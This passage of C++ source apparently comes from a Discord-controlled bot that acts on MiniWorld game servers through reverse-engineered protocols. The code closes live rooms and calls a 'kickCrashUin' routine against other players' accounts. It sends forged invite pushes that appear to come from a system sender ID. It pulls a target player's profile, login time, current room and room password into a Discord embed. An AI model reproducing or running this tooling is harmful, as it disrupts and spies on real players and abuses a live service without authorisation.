    std::vector<TargetRoom> targets;
    for (auto& f : listFuts) {
        auto [wid, mname, rms] = f.get();
        for (const auto& rm : rms) {
            std::string rid = jstr(rm, "room_id");
            std::string ou = jstr(rm, "owner_uin");
            if (rid.empty()) continue;
            bool mine = isOwnedUin(ou) || extraOwnedIds.count(rid) > 0;
            bool take = (mode == CloseMode::ALL_ROOMS)
                     || (mode == CloseMode::OWNED_ONLY && mine)
                     || (mode == CloseMode::OTHER_ONLY && !mine);
            if (take) {
                std::vector<std::string> ul;
                if (rm.contains("uin_list") && rm["uin_list"].is_array()) {
                    for (const auto& u : rm["uin_list"]) {
                        if (u.is_string()) ul.push_back(u.get<std::string>());
                    }
                }
                targets.push_back({rid, wid, mname, ou, std::move(ul)});
            }
        }
    }
    if (dryRun) {
        std::printf("%s [keeper] DRY RUN (%s) would target %zu room(s)\n",
                    timeStr().c_str(), closeModeLabel(mode), targets.size());
        std::fflush(stdout);
        out.closedCnt = (int)targets.size();
        return out;
    }
    if (targets.empty()) {
        std::printf("%s [keeper] %s: 0 matching rooms live\n", timeStr().c_str(), closeModeLabel(mode));
        std::fflush(stdout);
        return out;
    }
    std::vector<std::pair<TargetRoom, std::future<json>>> cfuts;
    for (const auto& t : targets) {
        cfuts.push_back({t, std::async(std::launch::async, [t]() {
            return closeCloudRoom(t.rid, t.wid);
        })});
    }
    bool doKick = (mode == CloseMode::OTHER_ONLY || mode == CloseMode::ALL_ROOMS);
    std::unordered_set<int64_t> kickedUins;
    for (auto& [t, f] : cfuts) {
        json r = f.get();
        bool cOk = r.value("ok", false) || r.value("already_closed", false);
        if (cOk) ++out.closedCnt;
        int roomKicked = 0;
        if (doKick) {
            std::vector<int64_t> kickList;
            for (const auto& us : t.uins) {
                if (isAllDigits(us)) {
                    int64_t u = std::stoll(us);
                    if (u > 1000 && !isOwnedUin(us) && !kickedUins.count(u)) {
                        kickList.push_back(u);
                        kickedUins.insert(u);
                    }
                }
            }
            if (isAllDigits(t.owner)) {
                int64_t u = std::stoll(t.owner);
                if (u > 1000 && !isOwnedUin(t.owner) && !kickedUins.count(u)) {
                    kickList.push_back(u);
                    kickedUins.insert(u);
                }
            }
            for (size_t i = 0; i < std::min<size_t>(kickList.size(), 6); ++i) {
                if (kickCrashUin(kickList[i], auth.uin)) {
                    ++roomKicked;
                    ++out.kickedCnt;
                }
            }
        }
        out.items.push_back({t.rid, t.wid, t.mname, t.owner, cOk, roomKicked});
    }
    std::printf("%s [keeper] %s: closed %d/%zu room(s), kicked %d non-owned UIN(s)\n",
                timeStr().c_str(), closeModeLabel(mode), out.closedCnt, targets.size(), out.kickedCnt);
    std::fflush(stdout);
    return out;
}

std::vector<std::pair<std::string, std::string>> resolvePresetMaps(const std::string& preset) {
    std::string k = toLowerAscii(trim(preset));
    if (k == "all_4" || k == "all4" || k == "4map" || k == "all") {
        return {
            {"36521411564844", "Hat (Moi)"},
            {"2750024525865", "Tro chuyen New"},
            {"28979242605730", "tro chuyen"},
            {"93841824859991", "Hat Version New"}
        };
    }
    if (k == "hat" || k == "hat_main" || k == "36521411564844") {
        return {{"36521411564844", "Hat (Moi)"}};
    }
    if (k == "hat_vnew" || k == "hatvnew" || k == "93841824859991") {
        return {{"93841824859991", "Hat Version New"}};
    }
    if (k == "chat" || k == "chat_main" || k == "2750024525865") {
        return {{"2750024525865", "Tro chuyen New"}};
    }
    if (k == "chat_old" || k == "trochuyen" || k == "28979242605730") {
        return {{"28979242605730", "tro chuyen"}};
    }
    if (k == "both_main" || k == "2map") {
        return {
            {"36521411564844", "Hat (Moi)"},
            {"2750024525865", "Tro chuyen New"}
        };
    }
    return {
        {"36521411564844", "Hat (Moi)"},
        {"2750024525865", "Tro chuyen New"},
        {"28979242605730", "tro chuyen"},
        {"93841824859991", "Hat Version New"}
    };
}

// ---------------------------------------------------------------------------
// Live Healthcheck HTTP Server (for HuggingFace Spaces / Koyeb / Render)
// ---------------------------------------------------------------------------
std::mutex gStatusMtx;
json gLatestStatus = {{"state", "starting"}, {"total_spawned", 0}};

void runHealthServer(int port, std::atomic<bool>& stopFlag) {
    SockType srv = socket(AF_INET, SOCK_STREAM, 0);
    if (srv == BAD_SOCK) return;
    int opt = 1;
#ifdef _WIN32
    setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, reinterpret_cast<const char*>(&opt), sizeof(opt));
#else
    setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
#endif
    sockaddr_in sa{};
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = INADDR_ANY;
    sa.sin_port = htons((uint16_t)port);
    if (bind(srv, reinterpret_cast<sockaddr*>(&sa), sizeof(sa)) != 0 || listen(srv, 8) != 0) {
        closeSock(srv);
        return;
    }
    std::printf("%s [http] Health server listening on 0.0.0.0:%d\n", timeStr().c_str(), port);
    std::fflush(stdout);
    while (!stopFlag.load()) {
        setSockTimeout(srv, 1000);
        SockType cli = accept(srv, nullptr, nullptr);
        if (cli == BAD_SOCK) continue;
        setSockTimeout(cli, 1000);
        char reqBuf[1024];
        (void)recv(cli, reqBuf, sizeof(reqBuf), 0);
        std::string body;
        {
            std::lock_guard<std::mutex> lk(gStatusMtx);
            body = gLatestStatus.dump(2);
        }
        std::string resp =
            "HTTP/1.1 200 OK\r\n"
            "Content-Type: application/json\r\n"
            "Connection: close\r\n"
            "Content-Length: " + std::to_string(body.size()) + "\r\n\r\n" + body;
        sendAllBytes(cli, resp.data(), resp.size());
        closeSock(cli);
    }
    closeSock(srv);
}

// ---------------------------------------------------------------------------
// Cross-platform Discord Gateway v10 + REST Bot (headless, optional DISCORD_TOKEN)
// ---------------------------------------------------------------------------
std::atomic<bool> gHoldEnabled{true};
std::atomic<int> gHoldTarget{10};
std::string gHoldPreset = "all_4";
std::mutex gHoldMtx;
std::set<std::string> gRuntimeSpawnedIds;

#ifdef _WIN32
struct DiscordWsConn {
    HINTERNET hSession = nullptr;
    HINTERNET hConnect = nullptr;
    HINTERNET hWs = nullptr;
    std::mutex sendMtx;

    bool connect(const std::string& host, const std::string& path) {
        hSession = WinHttpOpen(L"DiscordBot (cloud_keeper, 1.0)", WINHTTP_ACCESS_TYPE_NO_PROXY,
                               WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!hSession) return false;
        WinHttpSetTimeouts(hSession, 15000, 15000, 15000, 120000);
        hConnect = WinHttpConnect(hSession, toWide(host).c_str(), INTERNET_DEFAULT_HTTPS_PORT, 0);
        if (!hConnect) { close(); return false; }
        HINTERNET hReq = WinHttpOpenRequest(hConnect, L"GET", toWide(path).c_str(), nullptr,
                                            WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
        if (!hReq) { close(); return false; }
#ifdef _MSC_VER
#pragma warning(push)
#pragma warning(disable: 4996)
#endif
        BOOL ok = WinHttpSetOption(hReq, WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET, nullptr, 0);
#ifdef _MSC_VER
#pragma warning(pop)
#endif
        if (!ok || !WinHttpSendRequest(hReq, WINHTTP_NO_ADDITIONAL_HEADERS, 0, nullptr, 0, 0, 0)
            || !WinHttpReceiveResponse(hReq, nullptr)) {
            WinHttpCloseHandle(hReq);
            close();
            return false;
        }
        hWs = WinHttpWebSocketCompleteUpgrade(hReq, 0);
        WinHttpCloseHandle(hReq);
        if (!hWs) { close(); return false; }
        return true;
    }

    bool sendText(const std::string& s) {
        std::lock_guard<std::mutex> lk(sendMtx);
        if (!hWs) return false;
        return WinHttpWebSocketSend(hWs, WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE,
                                    const_cast<char*>(s.data()), (DWORD)s.size()) == NO_ERROR;
    }

    bool recvText(std::string& out) {
        out.clear();
        char chunk[65536];
        while (true) {
            DWORD rd = 0;
            WINHTTP_WEB_SOCKET_BUFFER_TYPE bt{};
            if (WinHttpWebSocketReceive(hWs, chunk, sizeof(chunk), &rd, &bt) != NO_ERROR) return false;
            if (bt == WINHTTP_WEB_SOCKET_CLOSE_BUFFER_TYPE) return false;
            out.append(chunk, rd);
            if (bt != WINHTTP_WEB_SOCKET_UTF8_FRAGMENT_BUFFER_TYPE && bt != WINHTTP_WEB_SOCKET_BINARY_FRAGMENT_BUFFER_TYPE) {
                return true;
            }
        }
    }

    void close() {
        std::lock_guard<std::mutex> lk(sendMtx);
        if (hWs) { WinHttpCloseHandle(hWs); hWs = nullptr; }
        if (hConnect) { WinHttpCloseHandle(hConnect); hConnect = nullptr; }
        if (hSession) { WinHttpCloseHandle(hSession); hSession = nullptr; }
    }
};
#else
struct DiscordWsConn {
    SockType sock = BAD_SOCK;
    SSL_CTX* ctx = nullptr;
    SSL* ssl = nullptr;
    std::vector<uint8_t> extra;
    std::mutex sendMtx;

    bool sslReadExact(uint8_t* dst, size_t n) {
        size_t got = 0;
        if (!extra.empty()) {
            size_t take = std::min(n, extra.size());
            std::memcpy(dst, extra.data(), take);
            extra.erase(extra.begin(), extra.begin() + (ptrdiff_t)take);
            got += take;
        }
        while (got < n) {
            int r = SSL_read(ssl, dst + got, (int)(n - got));
            if (r <= 0) return false;
            got += (size_t)r;
        }
        return true;
    }

    bool sslWriteAll(const void* data, size_t len) {
        const uint8_t* p = static_cast<const uint8_t*>(data);
        size_t sent = 0;
        while (sent < len) {
            int r = SSL_write(ssl, p + sent, (int)(len - sent));
            if (r <= 0) return false;
            sent += (size_t)r;
        }
        return true;
    }

    bool sendFrame(uint8_t opcode, const uint8_t* payload, size_t len) {
        std::lock_guard<std::mutex> lk(sendMtx);
        if (!ssl) return false;
        uint8_t mask[4];
        randomBytes(mask, 4);
        std::vector<uint8_t> frame;
        frame.reserve(14 + len);
        frame.push_back((uint8_t)(0x80 | (opcode & 0x0F)));
        if (len < 126) frame.push_back((uint8_t)(0x80 | len));
        else if (len < 65536) { frame.push_back(0x80 | 126); frame.push_back((uint8_t)(len >> 8)); frame.push_back((uint8_t)len); }
        else {
            frame.push_back(0x80 | 127);
            uint64_t n64 = len;
            for (int i = 7; i >= 0; --i) frame.push_back((uint8_t)((n64 >> (i * 8)) & 0xFF));
        }
        frame.insert(frame.end(), mask, mask + 4);
        for (size_t i = 0; i < len; ++i) frame.push_back(payload[i] ^ mask[i & 3]);
        return sslWriteAll(frame.data(), frame.size());
    }

    bool connect(const std::string& host, const std::string& path) {
        addrinfo hints{};
        hints.ai_family = AF_INET;
        hints.ai_socktype = SOCK_STREAM;
        addrinfo* res = nullptr;
        if (getaddrinfo(host.c_str(), "443", &hints, &res) != 0 || !res) return false;
        sock = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
        if (sock == BAD_SOCK) { freeaddrinfo(res); return false; }
        setSockTimeout(sock, 120000);
        if (::connect(sock, res->ai_addr, (int)res->ai_addrlen) != 0) {
            freeaddrinfo(res);
            close();
            return false;
        }
        freeaddrinfo(res);
        ctx = SSL_CTX_new(TLS_client_method());
        if (!ctx) { close(); return false; }
        ssl = SSL_new(ctx);
        SSL_set_tlsext_host_name(ssl, host.c_str());
        SSL_set_fd(ssl, sock);
        if (SSL_connect(ssl) <= 0) { close(); return false; }

        uint8_t keyRaw[16];
        randomBytes(keyRaw, 16);
        std::string req =
            "GET " + path + " HTTP/1.1\r\n"
            "Host: " + host + "\r\n"
            "Upgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            "Sec-WebSocket-Key: " + base64Encode(keyRaw, 16) + "\r\n"
            "Sec-WebSocket-Version: 13\r\n\r\n";
        if (!sslWriteAll(req.data(), req.size())) { close(); return false; }

        std::string hdr;
        char buf[2048];
        while (hdr.find("\r\n\r\n") == std::string::npos) {
            int r = SSL_read(ssl, buf, sizeof(buf));
            if (r <= 0) { close(); return false; }
            hdr.append(buf, (size_t)r);
            if (hdr.size() > 16384) { close(); return false; }
        }
        size_t endHdr = hdr.find("\r\n\r\n");
        if (hdr.substr(0, hdr.find("\r\n")).find("101") == std::string::npos) { close(); return false; }
        if (endHdr + 4 < hdr.size()) extra.assign(hdr.begin() + (ptrdiff_t)(endHdr + 4), hdr.end());
        return true;
    }

    bool pollReadable(int timeoutMs) {
        if (!extra.empty() || (ssl && SSL_pending(ssl) > 0)) return true;
        if (sock == BAD_SOCK) return false;
        fd_set rfds;
        FD_ZERO(&rfds);
        FD_SET(sock, &rfds);
        timeval tv{timeoutMs / 1000, (timeoutMs % 1000) * 1000};
        return select(sock + 1, &rfds, nullptr, nullptr, &tv) > 0;
    }

    bool sendText(const std::string& s) {
        return sendFrame(1, reinterpret_cast<const uint8_t*>(s.data()), s.size());
    }

    bool recvText(std::string& out) {
        out.clear();
        while (true) {
            uint8_t fhdr[2]{};
            if (!sslReadExact(fhdr, 2)) return false;
            bool fin = (fhdr[0] & 0x80) != 0;
            uint8_t op = fhdr[0] & 0x0F;
            uint64_t flen = fhdr[1] & 0x7F;
            if (flen == 126) {
                uint8_t ext[2]{};
                if (!sslReadExact(ext, 2)) return false;
                flen = ((uint64_t)ext[0] << 8) | ext[1];
            } else if (flen == 127) {
                uint8_t ext[8]{};
                if (!sslReadExact(ext, 8)) return false;
                flen = 0;
                for (int i = 0; i < 8; ++i) flen = (flen << 8) | ext[i];
            }
            uint8_t fmask[4]{};
            bool masked = (fhdr[1] & 0x80) != 0;
            if (masked && !sslReadExact(fmask, 4)) return false;
            if (flen > 8388608ULL) return false;
            std::vector<uint8_t> data((size_t)flen);
            if (flen > 0 && !sslReadExact(data.data(), (size_t)flen)) return false;
            if (masked) for (size_t i = 0; i < data.size(); ++i) data[i] ^= fmask[i & 3];
            if (op == 8) return false;
            if (op == 9) { sendFrame(10, data.data(), data.size()); continue; }
            if (op == 10) continue;
            out.append(reinterpret_cast<const char*>(data.data()), data.size());
            if (fin) return true;
        }
    }

    void close() {
        std::lock_guard<std::mutex> lk(sendMtx);
        if (ssl) { SSL_shutdown(ssl); SSL_free(ssl); ssl = nullptr; }
        if (ctx) { SSL_CTX_free(ctx); ctx = nullptr; }
        if (sock != BAD_SOCK) { closeSock(sock); sock = BAD_SOCK; }
        extra.clear();
    }
};
#endif

json discordRest(const std::string& token, const std::string& method, const std::string& path, const json& body = json()) {
    std::string url = "https://discord.com/api/v10" + path;
    std::string bStr = body.is_null() ? "" : body.dump(-1, ' ', false, json::error_handler_t::replace);
    std::vector<std::pair<std::string, std::string>> hdrs = {
        {"Authorization", "Bot " + token},
        {"User-Agent", "DiscordBot (cloud_keeper, 1.0)"}
    };
    if (!body.is_null()) hdrs.push_back({"Content-Type", "application/json"});
    HttpResp hr = httpReq(method, url, bStr, hdrs, 10000);
    if (hr.body.empty()) return json{{"_status", hr.status}};
    try { return json::parse(hr.body); } catch (...) { return json{{"_status", hr.status}}; }
}

void discordReply(const std::string& token, const std::string& chId, const std::string& msgId, const std::string& text) {
    json payload = {{"content", text.substr(0, 1950)}};
    if (!msgId.empty()) payload["message_reference"] = {{"message_id", msgId}, {"fail_if_not_exists", false}};
    discordRest(token, "POST", "/channels/" + chId + "/messages", payload);
}

std::string replaceAllStr(std::string s, const std::string& from, const std::string& to) {
    if (from.empty()) return s;
    size_t pos = 0;
    while ((pos = s.find(from, pos)) != std::string::npos) {
        s.replace(pos, from.size(), to);
        pos += to.size();
    }
    return s;
}

std::string formatTsLocal(int64_t ts) {
    if (ts <= 0) return "-";
    std::time_t tt = (std::time_t)(ts + 7 * 3600);
    std::tm tmv{};
#ifdef _WIN32
    gmtime_s(&tmv, &tt);
#else
    gmtime_r(&tt, &tmv);
#endif
    char buf[32]{};
    std::strftime(buf, sizeof(buf), "%Y-%m-%d %H:%M:%S", &tmv);
    return buf;
}

json shequProfileGet(const std::string& actAndParams) {
    for (int attempt = 0; attempt < 2; ++attempt) {
        AuthToken tok = ensureAuth(attempt > 0);
        if (tok.s2.empty()) return json();
        std::string tsStr = std::to_string((int64_t)nowSec());
        std::string uinStr = std::to_string(tok.uin);
        std::string auth = md5Hex(tsStr + tok.s2 + uinStr);
        std::string url = "http://shequ.miniworldgame.com:8080/miniw/profile/?" + actAndParams
                        + "&json=1&time=" + tsStr + "&auth=" + auth + "&s2t=" + urlEncode(tok.s2t)
                        + "&uin=" + uinStr + "&ver=" + CONFIG::APP_VER_STR
                        + "&apiid=" + CONFIG::CHANNEL + "&lang=10&country=" + CONFIG::COUNTRY + "&apply_id=1";
        HttpResp hr = httpReq("GET", url, "", {{"User-Agent", "MiniWorld/1.7.15"}, {"Accept", "*/*"}}, 8000);
        if (!hr.ok() || hr.body.empty()) continue;
        std::string txt = trim(hr.body);
        if (txt.rfind("error", 0) == 0 || txt.rfind("fail", 0) == 0) continue;
        try { return json::parse(txt); } catch (...) {}
    }
    return json();
}

json buildFullProfileEmbed(int64_t targetUin) {
    std::string uStr = std::to_string(targetUin);
    auto futBatch = std::async(std::launch::async, [uStr]() {
        return shequProfileGet("act=getProfileBatch&op_uin_list=" + uStr);
    });
    auto futCreator = std::async(std::launch::async, [uStr]() {
        return shequProfileGet("act=getCreatorInfo&op_uin=" + uStr);
    });
    auto futFriend = std::async(std::launch::async, [targetUin]() {
        return cpQueryFriendInfo(targetUin);
    });

    json batch = futBatch.get();
    json creator = futCreator.get();
    json fi = futFriend.get();

    json entry = json::object();
    if (batch.is_array() && !batch.empty() && batch[0].is_object()) entry = batch[0];
    else if (batch.is_object() && !batch.empty()) entry = batch;

    json p = (entry.contains("profile") && entry["profile"].is_object()) ? entry["profile"] : entry;
    json base = (entry.contains("baseinfo") && entry["baseinfo"].is_object()) ? entry["baseinfo"] : json::object();
    if (base.empty() && fi.is_object() && fi.contains("baseinfo") && fi["baseinfo"].is_object()) {
        base = fi["baseinfo"];
    }
    json ri = json::object();
    if (p.contains("RoleInfo") && p["RoleInfo"].is_object()) ri = p["RoleInfo"];
    else if (base.contains("RoleInfo") && base["RoleInfo"].is_object()) ri = base["RoleInfo"];

    std::string nick = jstr(ri, "NickName");
    if (nick.empty()) nick = jstr(p, "NickName", jstr(p, "nickName", jstr(p, "name")));
    bool found = !nick.empty() || !base.empty() || (fi.is_object() && !fi.empty());

    bool online = fi.is_object() && fi.contains("online") && ((fi["online"].is_boolean() && fi["online"].get<bool>()) || (fi["online"].is_number_integer() && fi["online"].get<int64_t>() != 0));
    json rs = (fi.is_object() && fi.contains("statusinfo")) ? parseLuaStatusinfo(fi["statusinfo"]) : json::object();
    json rstat = (fi.is_object() && fi.contains("roomstatus") && fi["roomstatus"].is_object()) ? fi["roomstatus"] : json::object();
    std::string rid = jstr(rs, "room_id", jstr(rstat, "roomid"));
    std::string rname = jstr(rs, "room_name");
    std::string rpwd = jstr(rs, "room_password");
    std::string roomLine = (!rid.empty())
        ? ("Trong phong `" + rid + "`" + (rname.empty() ? "" : (" (" + rname + ")")) + (rpwd.empty() ? "" : (" | Pass: `" + rpwd + "`")))
        : (online ? "Online (ngoai sanh)" : "Offline");

    auto valOr = [](const json& obj, const char* key, const std::string& def = "-") -> std::string {
        if (!obj.is_object() || !obj.contains(key) || obj[key].is_null()) return def;
        const auto& v = obj[key];
        if (v.is_string()) { std::string s = trim(v.get<std::string>()); return s.empty() ? def : s; }
        if (v.is_number_integer()) return std::to_string(v.get<int64_t>());
        if (v.is_number_float()) return std::to_string(v.get<double>());
        if (v.is_boolean()) return v.get<bool>() ? "Co" : "Khong";
        return def;
    };

    json headerObj = (p.contains("header") && p["header"].is_object()) ? p["header"] : json::object();
    json permObj = (p.contains("permission") && p["permission"].is_object()) ? p["permission"] : json::object();
    json pCreator = (p.contains("creator") && p["creator"].is_object()) ? p["creator"] : json::object();
    json relObj = (p.contains("relation") && p["relation"].is_object()) ? p["relation"] : json::object();

    std::string headerUrl = jstr(headerObj, "url");
    std::string clvStr = valOr(creator, "level", valOr(pCreator, "level"));
    std::string mood = replaceAllStr(trim(jstr(p, "mood_text")), "\n", " ");
    if (mood.empty()) mood = "-";
    size_t skinsCount = (ri.contains("AvatarSkin") && ri["AvatarSkin"].is_array()) ? ri["AvatarSkin"].size() : 0;
    bool miniShow = (jint(permObj, "display", 0) == 2);

    std::string genderStr = "-";
    if (p.contains("gender") && p["gender"].is_number_integer()) {
        int g = p["gender"].get<int>();
        genderStr = (g == 1) ? "Nam" : ((g == 2) ? "Nu" : "Khac");
    }
    std::string countryStr = valOr(p, "country");

    std::string desc;
    desc += "**UID:** `" + uStr + "` | **Trang thai:** **" + roomLine + "**\n";
    desc += "**Quoc gia:** " + countryStr + " | **Gioi tinh:** " + genderStr + "\n";
    desc += "**Model / SkinID:** `" + valOr(ri, "Model") + "` / `" + valOr(ri, "SkinID") + "` | **CltVer / ApiID:** `" + valOr(base, "CltVersion") + "` / `" + valOr(base, "ApiID") + "`\n";
    desc += "**Creator Level:** " + clvStr + " | **Tong luot tai:** " + valOr(p, "all_download_count") + "\n";
    desc += "**Ban be / Theo doi:** " + valOr(relObj, "friend_eachother") + " / " + valOr(relObj, "friend_beattention") + "\n";
    desc += "**Tam trang:** " + mood + "\n";
    desc += "**So skin avatar:** " + std::to_string(skinsCount) + " | **Mini Show:** " + (miniShow ? "Hien" : "An") + "\n";
    desc += "**Dang nhap cuoi (VN):** `" + formatTsLocal(jint(base, "LastLoginTime", 0)) + "`";

    json emb = {
        {"title", "[Cloud GitHub] " + (nick.empty() ? ("UID " + uStr) : nick)},
        {"description", desc.substr(0, 4000)},
        {"color", found ? 0x57F287 : 0x5865F2},
        {"footer", {{"text", "MiniWorld Cloud GitHub 24/7 | Ho so day du qua shequ + chatpush"}}}
    };
    if (!headerUrl.empty()) emb["thumbnail"] = {{"url", headerUrl}};
    return emb;
}

json cloudInviteUid(int64_t desUin, const std::string& spec, const std::string& roomTitleIn, const std::string& password) {
    std::string wid = "36521411564844";
    std::string rid;
    std::string mname = "Hat (Moi)";
    if (spec.find('_') != std::string::npos) {
        rid = spec;
    } else if (!spec.empty()) {
        auto ml = resolvePresetMaps(spec);
        if (!ml.empty()) { wid = ml[0].first; mname = ml[0].second; }
        else if (isAllDigits(spec)) { wid = spec; }
    }
    AuthToken auth = ensureAuth(false);
    if (auth.s2.empty()) return json{{"ok", false}, {"error", "no_auth"}};

    if (rid.empty()) {
        auto live = listMapRooms(wid);
        for (const auto& rm : live) {
            if (isOwnedUin(jstr(rm, "owner_uin"))) {
                rid = jstr(rm, "room_id");
                break;
            }
        }
        if (rid.empty()) {
            json cr = createCloudRoom(wid, 6, password);
            if (cr.value("ok", false)) rid = jstr(cr, "room_id");
            else return json{{"ok", false}, {"error", "create_room_failed"}};
        }
    }

    std::string rname = trim(roomTitleIn).empty() ? mname : trim(roomTitleIn);
    std::string pwTableStr = "{[\"pw\"]=\"" + replaceAllStr(password, "\"", "\\\"")
                           + "\",[\"rid\"]=\"" + replaceAllStr(rid, "\"", "\\\"") + "\"}";
    int64_t worldIdVal = isAllDigits(wid) ? std::stoll(wid) : 36521411564844LL;
    json extendObj = {
        {"RoomType", "Onekey_Rent_Room"},
        {"InviterName", "MiniBot"},
        {"RoomName", rname},
        {"RoomUin", auth.uin},
        {"RoomId", -2},
        {"PlayerNum", 1},
        {"PlayerMaxNum", 6},
        {"RoomVer", CONFIG::APP_VER},
        {"Password", pwTableStr},
        {"Type", "InviteJoinRoomA"},
        {"WorldID", worldIdVal},
        {"bolJoinWhenPlaying", 1},
        {"bolSettlement", 0}
    };
    std::string jsonExt = extendObj.dump(-1, ' ', false, json::error_handler_t::replace);
    std::string encStr = urlEncode(base64Encode(reinterpret_cast<const uint8_t*>(jsonExt.data()), jsonExt.size()));
    int64_t tsNow = (int64_t)nowSec();
    bool ok = false;
    ok = cpRoutemore("friend.msg", desUin, {json{
        {"cmd", "chat_notify"}, {"src_uin", 1000}, {"des_uin", desUin},
        {"send_time", tsNow}, {"ts", tsNow}, {"show_type", 1}, {"chat_msg", rname},
        {"online", true}, {"chat_from", 0}, {"pushchannel", 0}, {"extend_data", encStr}
    }}, auth.uin) || ok;
    ok = cpRoutemore("InviteJoinRoom", desUin, {json{
        {"RoomState", "load_begin"}, {"Msg", rname}, {"PassWorld", pwTableStr}
    }}, auth.uin) || ok;
    ok = cpRoutemore("InviteJoinRoom", desUin, {json{
        {"RoomState", "load_end"}, {"Msg", rname}, {"PassWorld", pwTableStr}
    }}, auth.uin) || ok;
    return json{{"ok", ok}, {"room_id", rid}, {"map_id", wid}};
}

bool acchmRenameWs(int64_t uin, const std::string& token, const std::string& devId, const std::string& newName, int64_t& outCode) {
    outCode = -1;
    HttpResp cResp = httpReq("GET", CONFIG::ACCHM_WS_CONN_URL, "", {}, 5000);
    if (!cResp.ok()) return false;
    std::string rest = trim(cResp.body);
    if (rest.rfind("ws://", 0) == 0) rest = rest.substr(5);
    else if (rest.rfind("http://", 0) == 0) rest = rest.substr(7);
    size_t slash = rest.find('/');
    std::string hostPort = (slash == std::string::npos) ? rest : rest.substr(0, slash);
    std::string path = (slash == std::string::npos) ? "/" : rest.substr(slash);
    size_t colon = hostPort.find(':');
    std::string host = (colon == std::string::npos) ? hostPort : hostPort.substr(0, colon);
    std::string portStr = (colon == std::string::npos) ? "80" : hostPort.substr(colon + 1);

    addrinfo hints{}; hints.ai_family = AF_INET; hints.ai_socktype = SOCK_STREAM;
    addrinfo* res = nullptr;
    if (getaddrinfo(host.c_str(), portStr.c_str(), &hints, &res) != 0 || !res) return false;
    SockType sock = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (sock == BAD_SOCK) { freeaddrinfo(res); return false; }
    setSockTimeout(sock, 6000);
    if (connect(sock, res->ai_addr, (int)res->ai_addrlen) != 0) { freeaddrinfo(res); closeSock(sock); return false; }
    freeaddrinfo(res);

    uint8_t keyRaw[16]; randomBytes(keyRaw, 16);
    std::string req = "GET " + path + " HTTP/1.1\r\nHost: " + hostPort + "\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: "
                    + base64Encode(keyRaw, 16) + "\r\nSec-WebSocket-Version: 13\r\n\r\n";
    if (!sendAllBytes(sock, req.data(), req.size())) { closeSock(sock); return false; }

    std::string hdr; char buf[2048];
    while (hdr.find("\r\n\r\n") == std::string::npos) {
        int r = (int)recv(sock, buf, sizeof(buf), 0);
        if (r <= 0) { closeSock(sock); return false; }
        hdr.append(buf, (size_t)r);
        if (hdr.size() > 16384) { closeSock(sock); return false; }
    }
    size_t endHdr = hdr.find("\r\n\r\n");
    if (hdr.substr(0, hdr.find("\r\n")).find("101") == std::string::npos) { closeSock(sock); return false; }
    std::vector<uint8_t> extra;
    if (endHdr + 4 < hdr.size()) extra.assign(hdr.begin() + (ptrdiff_t)(endHdr + 4), hdr.end());
    auto recvBuf = [&](uint8_t* dst, size_t n) -> bool {
        size_t got = 0;
        if (!extra.empty()) {
            size_t take = std::min(n, extra.size());
            std::memcpy(dst, extra.data(), take);
            extra.erase(extra.begin(), extra.begin() + (ptrdiff_t)take);
            got += take;
        }
        return (got == n) || cpRecvExact(sock, dst + got, n - got);
    };
    auto recvMsg = [&](std::vector<uint8_t>& outRaw) -> bool {
        while (true) {
            uint8_t fhdr[2]{}; if (!recvBuf(fhdr, 2)) return false;
            uint8_t op = fhdr[0] & 0x0F; uint64_t flen = fhdr[1] & 0x7F;
            if (flen == 126) { uint8_t ext[2]{}; if (!recvBuf(ext, 2)) return false; flen = ((uint64_t)ext[0] << 8) | ext[1]; }
            else if (flen == 127) { uint8_t ext[8]{}; if (!recvBuf(ext, 8)) return false; flen = 0; for (int i = 0; i < 8; ++i) flen = (flen << 8) | ext[i]; }
            uint8_t fmask[4]{}; bool masked = (fhdr[1] & 0x80) != 0;
            if (masked && !recvBuf(fmask, 4)) return false;
            if (flen > 1048576) return false;
            std::vector<uint8_t> data((size_t)flen);
            if (flen > 0 && !recvBuf(data.data(), (size_t)flen)) return false;
            if (masked) for (size_t i = 0; i < data.size(); ++i) data[i] ^= fmask[i & 3];
            if (op == 8) return false;
            if (op == 9) { cpWsSendFrame(sock, data.data(), data.size(), 10); continue; }
            if (op == 1 || op == 2) { outRaw = std::move(data); return true; }
        }
    };

    std::vector<uint8_t> authMp;
    authMp.push_back(0x94); mpInt(authMp, 0); mpInt(authMp, 1); mpStr(authMp, token);
    authMp.push_back(0x89);
    mpStr(authMp, "appid"); mpInt(authMp, std::stoi(CONFIG::CHANNEL));
    mpStr(authMp, "uin"); mpInt(authMp, uin);
    mpStr(authMp, "lang"); mpStr(authMp, CONFIG::LANG);
    mpStr(authMp, "country"); mpStr(authMp, CONFIG::COUNTRY);
    mpStr(authMp, "zone"); mpStr(authMp, CONFIG::ZONE);
    mpStr(authMp, "device_id"); mpStr(authMp, devId);
    mpStr(authMp, "app_version"); mpStr(authMp, CONFIG::APP_VER_STR);
    mpStr(authMp, "channel"); mpInt(authMp, std::stoi(CONFIG::CHANNEL));
    mpStr(authMp, "client_type"); mpStr(authMp, CONFIG::CLIENT_TYPE);
    auto enc = xxteaEncrypt(authMp);
    if (!cpWsSendFrame(sock, enc.data(), enc.size(), 2)) { closeSock(sock); return false; }

    std::vector<uint8_t> raw;
    if (!recvMsg(raw)) { closeSock(sock); return false; }

    std::vector<uint8_t> renMp;
    renMp.push_back(0x97); mpInt(renMp, 0); mpStr(renMp, "baseinfo"); mpStr(renMp, "rename"); mpInt(renMp, 2); mpInt(renMp, 1001);
    renMp.push_back(0x94); renMp.push_back(0x96);
    for (int i = 0; i < 6; ++i) mpInt(renMp, 0);
    mpStr(renMp, newName); renMp.push_back(0xC2); renMp.push_back(0xC2); renMp.push_back(0x80);
    auto renc = xxteaEncrypt(renMp);
    if (!cpWsSendFrame(sock, renc.data(), renc.size(), 2)) { closeSock(sock); return false; }

    for (int t = 0; t < 6; ++t) {
        if (!recvMsg(raw)) break;
